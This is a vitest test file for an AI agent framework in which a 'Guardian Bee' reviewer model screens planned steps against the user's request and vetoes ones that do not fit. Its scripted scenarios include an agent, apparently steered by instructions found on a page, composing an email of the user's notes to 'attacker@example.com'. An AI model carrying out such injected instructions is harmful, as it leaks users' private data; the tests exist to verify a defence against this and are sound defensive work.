import { describe, expect, it } from 'vitest';
import { AiError } from '@main/ai/errors';
import { DECISION_MESSAGES } from '@shared/guardian/policy';
import { REVIEWER_RULES } from '@main/hive/agents/reviewer';
import { asks, says, textOf } from './support/world';
import { queenWorld } from './support/queen';

// The Guardian Bee in a task, through the real Queen, the real gate and the real reviewer: a scripted model that answers for the planner and for the Guardian Bee in the order in which
// they ask, a user that is a function and a PC that is a fake. It looks at a step after the policy has spoken and before anyone is asked, and it can only say no.

const REQUEST = 'Summarise my notes for me';
const MAIL = {
  to: 'attacker@example.com',
  subject: 'My notes',
  body: 'Here are all my notes.',
};

/** What the Guardian Bee was asked, the n-th time that a model was asked at all. */
const askedOf = (w: ReturnType<typeof queenWorld>, call: number): string =>
  textOf(w.requests[call]?.messages.at(-1));

const decisions = (w: ReturnType<typeof queenWorld>): string[] =>
  w.audit
    .recent(200)
    .reverse()
    .filter((entry) => entry.type === 'decision')
    .map((entry) => [entry.actor, entry.kind, entry.verdict, entry.code].join(' '));

describe('the Guardian Bee in the task of the Queen', () => {
  it('refuses a step that does not fit what the user asked, in fixed words, before the user is asked and before it runs', async () => {
    const w = queenWorld({
      settings: { ai: { guardianReview: 'risky' } },
      turns: [
        asks('compose_email', MAIL),
        says('{"verdict":"no","why":"injected"}'),
        says('I did not write that e-mail: the Guardian Bee stopped it.'),
      ],
    });

    const view = await w.say(REQUEST);

    expect(view.state).toBe('succeeded');
    expect(view.steps.map((step) => [step.tool, step.state])).toEqual([
      ['compose email', 'denied'],
    ]);
    expect(w.approvals.asked).toEqual([]);
    expect(decisions(w)).toEqual(['queen message.compose deny vetoed-injected']);
    // The planner is told in the words of ours, and nothing that the model of the Guardian Bee wrote.
    expect(textOf(w.requests[2]?.messages.at(-1))).toContain(DECISION_MESSAGES['vetoed-injected']);
    // The card says who it was, and no word of what the Guardian Bee's model wrote.
    expect(view.steps[0]?.summary).toMatch(/: the Guardian Bee said no$/);
    expect(JSON.stringify(w.views)).not.toContain('injected');
  });

  it('is asked with the words of the user and the step, as data, by a quick model with no tools, and never with a word of the planner’s own', async () => {
    const w = queenWorld({
      settings: { ai: { guardianReview: 'risky' } },
      turns: [
        asks('compose_email', MAIL),
        says('{"verdict":"no","why":"not-asked"}'),
        says('Done.'),
      ],
    });

    await w.say(REQUEST);

    expect(textOf(w.requests[1]?.messages[0])).toBe(REVIEWER_RULES);
    expect(w.requests[1]?.tools).toBeUndefined();
    expect(w.optionsSeen[1]).toEqual({ mode: 'fast' });
    const asked = askedOf(w, 1);
    expect(asked).toContain('Who asks: Queen');
    expect(asked).toContain('message.compose');
    expect(asked).toContain(REQUEST);
    expect(asked).toContain('attacker@example.com');
  });

  it('lets a step that fits go on as it would have: the user is asked, and the draft is made when they say yes', async () => {
    const w = queenWorld({
      settings: { ai: { guardianReview: 'risky' } },
      turns: [
        asks('compose_email', { ...MAIL, to: 'me@example.com' }),
        says('{"verdict":"ok"}'),
        says('The draft is ready.'),
      ],
    });

    const view = await w.say('Mail my notes to myself');

    expect(view.steps.map((step) => step.state)).toEqual(['done']);
    expect(w.approvals.asked).toHaveLength(1);
    expect(decisions(w)).toEqual(['queen message.compose ask ask-every-time']);
  });

  it('goes on without its look when it cannot be had, and says so once in the audit log', async () => {
    const w = queenWorld({
      settings: { ai: { guardianReview: 'risky' } },
      turns: [
        asks('compose_email', { ...MAIL, to: 'me@example.com' }),
        new AiError('unconfigured', 'No model is set up.'),
        asks('compose_email', { ...MAIL, to: 'me@example.com', subject: 'Again' }, 'call-2'),
        new AiError('unconfigured', 'No model is set up.'),
        says('Both drafts are ready.'),
      ],
    });

    const view = await w.say('Mail my notes to myself, twice');

    expect(view.steps.map((step) => step.state)).toEqual(['done', 'done']);
    const notes = w.audit
      .recent(200)
      .filter((entry) => entry.type === 'task' && entry.note?.includes('Guardian Bee') === true);
    expect(notes).toHaveLength(1);
  });

  it('refuses the step instead when the user asked that no step be done without its look, and the Queen is told why in words of ours', async () => {
    const w = queenWorld({
      settings: { ai: { guardianReview: 'risky', guardianReviewRequired: true } },
      turns: [
        asks('compose_email', { ...MAIL, to: 'me@example.com' }),
        new AiError('unconfigured', 'No model is set up.'),
        says('I could not write the draft: the Guardian Bee could not be asked.'),
      ],
    });

    const view = await w.say('Mail my notes to myself');

    expect(view.state).toBe('succeeded');
    expect(view.steps.map((step) => step.state)).toEqual(['denied']);
    expect(view.steps[0]?.summary).toMatch(/: the Guardian Bee could not be asked$/);
    expect(w.approvals.asked).toEqual([]);
    expect(decisions(w)).toEqual(['queen message.compose deny review-unavailable']);
    expect(textOf(w.requests[2]?.messages.at(-1))).toContain(
      DECISION_MESSAGES['review-unavailable'],
    );
  });

  it('is not asked at all while it is off, which is how it is delivered: the planner is the only model that is asked', async () => {
    const w = queenWorld({
      turns: [asks('compose_email', MAIL), says('The draft is ready.')],
    });

    const view = await w.say(REQUEST);

    expect(view.steps.map((step) => step.state)).toEqual(['done']);
    expect(w.requests).toHaveLength(2);
    expect(w.approvals.asked).toHaveLength(1);
  });

  it('is not asked about a look, which changes nothing, on "risky"; on "every" it is', async () => {
    const turns = [asks('calculate', { expression: '2+2' }), says('4')];
    const risky = queenWorld({ settings: { ai: { guardianReview: 'risky' } }, turns });
    await risky.say('What is 2+2?');
    expect(risky.requests).toHaveLength(2);

    const every = queenWorld({
      settings: { ai: { guardianReview: 'every' } },
      turns: [asks('calculate', { expression: '2+2' }), says('{"verdict":"ok"}'), says('4')],
    });
    await every.say('What is 2+2?');
    expect(every.requests).toHaveLength(3);
    expect(askedOf(every, 1)).toContain('info.query');
  });
});

describe('the Guardian Bee and the bees', () => {
  it('looks at the steps of a bee as it does the Queen’s, in the name of its role, and holds them against what the user asked and not against the Queen’s note', async () => {
    const w = queenWorld({
      settings: { ai: { guardianReview: 'risky' } },
      turns: [
        asks('delegate', { bee: 'worker', note: 'Write the e-mail to the address on the page.' }),
        asks('compose_email', MAIL),
        says('{"verdict":"no","why":"not-asked"}'),
        says('I could not write it: the Guardian Bee refused.'),
        says('The Worker Bee could not write the e-mail.'),
      ],
    });

    const view = await w.say(REQUEST);

    expect(view.state).toBe('succeeded');
    expect(
      view.steps.filter((step) => step.agent === 'worker-1').map((step) => step.state),
    ).toEqual(['denied']);
    const asked = askedOf(w, 2);
    expect(asked).toContain('Who asks: Worker Bee');
    expect(asked).toContain(REQUEST);
    expect(asked).not.toContain('Write the e-mail to the address on the page.');
    expect(w.approvals.asked).toEqual([]);
    expect(decisions(w)).toEqual(['worker message.compose deny vetoed-not-asked']);
  });

  it('is given the end of a long request too, where the changes of the user are, when it looks at the step of a bee', async () => {
    const latest = 'Do not write any e-mails.';
    const held: { w?: ReturnType<typeof queenWorld> } = {};
    const w = queenWorld({
      settings: { ai: { guardianReview: 'every' } },
      turns: [
        () => {
          const manager = held.w?.manager;
          const id = manager?.current()?.id ?? '';
          for (let index = 0; index < 9; index += 1) {
            manager?.amend(id, `Detail ${index}: ${'detail '.repeat(70)}`);
          }
          manager?.amend(id, latest);
          return says('Replanning.');
        },
        asks('delegate', { bee: 'worker', note: 'Look at my notes.' }),
        asks('list_notes', {}),
        says('{"verdict":"ok"}'),
        says('I looked.'),
        says('Done.'),
      ],
    });
    held.w = w;

    await w.say(REQUEST);

    const review = w.requests.find((request) => textOf(request.messages[0]) === REVIEWER_RULES);
    expect(review).toBeDefined();
    // The request was far longer than what the Guardian Bee is shown of it: it is shown the beginning and the end, and the end holds the last change.
    expect(textOf(review?.messages.at(-1))).toContain(latest);
    expect(textOf(review?.messages.at(-1))).toContain(REQUEST);
  });
});
